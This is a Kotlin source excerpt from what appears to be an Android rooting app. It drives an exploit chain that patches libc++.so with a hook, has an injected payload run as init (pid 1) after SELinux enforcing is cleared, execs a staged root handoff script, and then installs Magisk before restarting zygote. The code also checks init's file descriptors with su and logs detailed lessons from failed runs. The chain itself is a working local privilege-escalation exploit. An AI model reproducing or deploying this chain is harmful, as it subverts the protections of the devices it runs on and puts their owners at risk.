     * UI uses this to hide the entry rather than leave a chip that looks
     * pressable and silently does nothing.
     */
    fun usedThisBoot(): Boolean = File("/dev/df").exists()

    /** Pre-flight only: write the hand-off script and syntax-check it.  No
     *  patching, no trigger, no reboot -- so a broken script costs nothing. */
    fun prepareScript(ctx: Context): String = writeHandoff(ctx)?.second ?: "!! cannot stage handoff scripts"

    /**
     * The script the payload execs once the module has cleared enforcing, plus
     * the static gate that decides whether it is worth a shot at all.
     *
     * The path is not a choice: `work/df32/payload32.S` has it baked in
     * (`s_script`), because the payload has no way to learn a path at run time
     * and no room to build one.  So this checks that the app's device-protected
     * files dir really resolves to the path in the blob and says so when it does
     * not -- otherwise the failure mode is "the chain ran and nothing happened",
     * which has cost days before.
     *
     * The `sh -n` is not belt-and-braces: it caught a missing `; ` that had been
     * shipping since the boot-protection step was written (2026-11-05 23:58).
     */
    private fun writeHandoff(ctx: Context): Pair<MagiskHandoff.Script, String>? {
        val script = MagiskHandoff.writeDfScript(ctx) ?: return null
        val path = script.path
        val logPath = script.log
        // Static gate, on the device, before anything is triggered.  The script
        // is assembled from a 60-append string builder; a stray quote in it has
        // already produced one silent no-op handoff (the `&;` parse error on
        // 2026-10-27).  `sh -n` costs 20 ms and turns that into a log line.
        val syntax = runCatching {
            val p = ProcessBuilder("/system/bin/sh", "-n", path)
                .redirectErrorStream(true).start()
            val out = p.inputStream.bufferedReader().readText().trim()
            "sh -n rc=${p.waitFor()}" + if (out.isEmpty()) "" else " :: " + out.take(200)
        }.getOrElse { "sh -n failed to run: $it" }
        val where = if (path == HANDOFF_PATH) "$path -> $logPath"
        else "$path  WARNING: payload has $HANDOFF_PATH baked in"
        return script to "$where  [$syntax]"
    }

    /**
     * init's descriptor table, checked against the one thing that made a soft
     * reboot fatal.
     *
     * `setprop ctl.restart zygote` is init doing fork+exec, and exec only closes
     * descriptors that carry O_CLOEXEC -- so anything the payload leaves open in
     * pid 1 ends up in the new zygote.  Zygote walks its own table before it
     * forks (FileDescriptorTable::Create -> FileDescriptorInfo::CreateFromFd)
     * and anything not on the fd_utils.cpp allowlist aborts the thread:
     *
     *     JNI FatalError called: (system_server) Not allowlisted (16): ...
     *
     * Measured 2026-11-06 02:20 on a boot that had just run the chain: init
     * fd 16 -> /dev/df with fdinfo flags 00, while init's /dev/null descriptors
     * read 0400002.  The payload now closes that descriptor; this line is the
     * judge of that claim and it runs BEFORE anyone tries a soft reboot, so a
     * regression costs a log line instead of a boot loop plus a hard reboot.
     *
     * It needs root, which is exactly what the run just obtained -- and if `su`
     * is unavailable it says so instead of quietly passing.
     */
    private fun initFdInvariant(): String {
        val out = runCatching { JailbreakActions.suExec("ls -l /proc/1/fd 2>&1", 4_000) }
            .getOrNull() ?: return "df-init-fd: cannot read /proc/1/fd (no su)"
        val legit = listOf("/dev/null", "/dev/kmsg", "/dev/device-mapper", "/proc/1/mounts")
        val unexpected = out.lineSequence()
            .mapNotNull { line -> line.substringAfter("->", "").trim().ifEmpty { null } }
            .filterNot { p ->
                p.startsWith("socket:") || p.startsWith("anon_inode:") || p.startsWith("mnt:") ||
                    legit.any { p.startsWith(it) }
            }
            .toList()
        val n = out.lineSequence().count { it.contains("->") }
        return if (unexpected.isEmpty()) "df-init-fd: clean ($n fds, nothing outside the allowlist)"
        else "df-init-fd: LEAKED $unexpected -- do NOT soft reboot, hard reboot instead"
    }

    fun runChain(ctx: Context, log: (String) -> Unit) {
        val h = writeHandoff(ctx)
        val script = h?.first
        log("df-chain: handoff " + (h?.second ?: "<no script>"))
        log(bridgeInstall(ctx))
        log(bridgeWriteCarrier(ctx))
        log(hookLibcxxStage2(ctx))
        val t0 = System.currentTimeMillis()
        spawnOrphan()

        // Wait for the script to finish, then put both patched files back.  The
        // hand-off is what needs root; the patches are what it cost, and there is
        // no reason to keep paying for them after `dfh-end`.
        val logFile = script?.log?.let { File(it) }
        val endMark = script?.let { "dfh-end:" + it.nonce }
        var finished = false
        val deadline = System.currentTimeMillis() + 90_000
        while (System.currentTimeMillis() < deadline) {
            Thread.sleep(1000)
            val txt = runCatching { logFile?.takeIf { it.isFile }?.readText() }.getOrNull()
            // Only THIS run's token counts.  A previous transcript (or a torn
            // one) can contain `dfh-end` and nothing else useful; accepting it
            // restored libc++.so while the payload was still running out of that
            // page -- 2026-11-06 01:37, module loaded, script never executed.
            if (txt != null && endMark != null && txt.contains(endMark)) { finished = true; break }
        }
        val elapsed = System.currentTimeMillis() - t0
        log("df-chain: script finished=$finished after $elapsed ms")
        // Restore ONLY when the payload is provably not executing out of the page
        // we are about to rewrite:
        //
        //   finished      -> C1 already exec'd the script, so init's thread left
        //                    our code long ago; safe.
        //   no /dev/df    -> the mutex was never created, the payload never ran;
        //                    safe.
        //   /dev/df but no end mark -> C1 may still be blocked in wait4 *inside*
        //                    that page.  Rewriting it is exactly the race that
        //                    killed a run at 01:37 (thread returned into getline's
        //                    bytes and died before execve).  So do not touch it:
        //                    the patches die at reboot, and a live hook that gates
        //                    on getpid()==1 is survivable, a panicking init is not.
        if (finished || !File("/dev/df").exists()) {
            log(restorePatches(ctx))
        } else {
            log("df-chain: NOT restoring -- /dev/df exists but no end mark, the " +
                "payload may still be inside the page being restored. Patches die " +
                "at reboot; hard reboot if the chain is needed again.")
        }
        log(initFdInvariant())

        // The chip reads RootProbe, and its rungs are the payload's file channel
        // and beacons -- none of which a df run leaves behind.  Re-probe live so
        // the home screen stops saying 未越狱 for a session that answers `su`.
        val probe = RootProbe.probe(ctx, live = true)
        log("df-chain: root probe -> ${probe.state} (${probe.evidence.take(90)})")

        val tail = runCatching {
            when {
                logFile == null -> "<no transcript path>"
                !logFile.isFile -> "<absent: the root child never ran the script>"
                else -> logFile.readText().takeLast(1200)
            }
        }.getOrElse { "unreadable: $it" }
        log("df-chain: transcript:")
        log(tail)

        // LAST STEP, and until now it was missing on this route only.
        //
        // The shell route does this in ExploitService (`rootedNow &&
        // softRebootAfterRun`), and it is not cosmetic: the hand-off has just
        // replaced /data/adb/magisk and let magiskd bind its magic-mounted tree,
        // but a mount is only visible to processes that START after it.  Without
        // a zygote restart, system_server -- and every service already running --
        // keeps the pre-mount view, so a module's files are "there" on disk and
        // invisible to the system.  `ctl.restart zygote` is what makes the new
        // mounts (and Zygisk) apply system-wide.
        //
        // Both routes now share the same command string AND the same epilogue;
        // the only remaining difference is who execs it (payload's root channel
        // vs. a child of init).
        //
        // Safe to do here, and it was not before: the descriptor the payload used
        // to leak into pid 1 was what made this fatal, and it is closed now; the
        // two patched files are already back by the time we get here, so the
        // restarted zygote is not inheriting a hook.  Gated on the hand-off having
        // actually finished, because a half-run is not worth a reboot.
        if (finished && probe.state == RootProbe.State.ROOTED &&
            Jailbreak.softRebootAfterRun(ctx)
        ) {
            log("df-chain: soft reboot (same epilogue as the shell route)")
            Thread.sleep(1500)
            JailbreakActions.softReboot(ctx)
        } else if (probe.state == RootProbe.State.ROOTED) {
            log("df-chain: root held, soft reboot is OFF or the hand-off did not " +
                "finish -- leaving the runtime alone")
        }
    }


    /** The verdict has to survive a panic that takes logcat with it. */
    private fun persist(ctx: Context, line: String) {
        runCatching {
            val de = ctx.createDeviceProtectedStorageContext()
            de.filesDir.mkdirs()
            File(de.filesDir, "dfhook.log").appendText(line + "\n")
        }
    }

    private fun hexToBytes(s: String): ByteArray =
        ByteArray(s.length / 2) { s.substring(it * 2, it * 2 + 2).toInt(16).toByte() }

    private fun hex(b: ByteArray): String {
        val sb = StringBuilder(b.size * 2)
        for (x in b) sb.append(String.format("%02x", x))
        return sb.toString()
    }
}
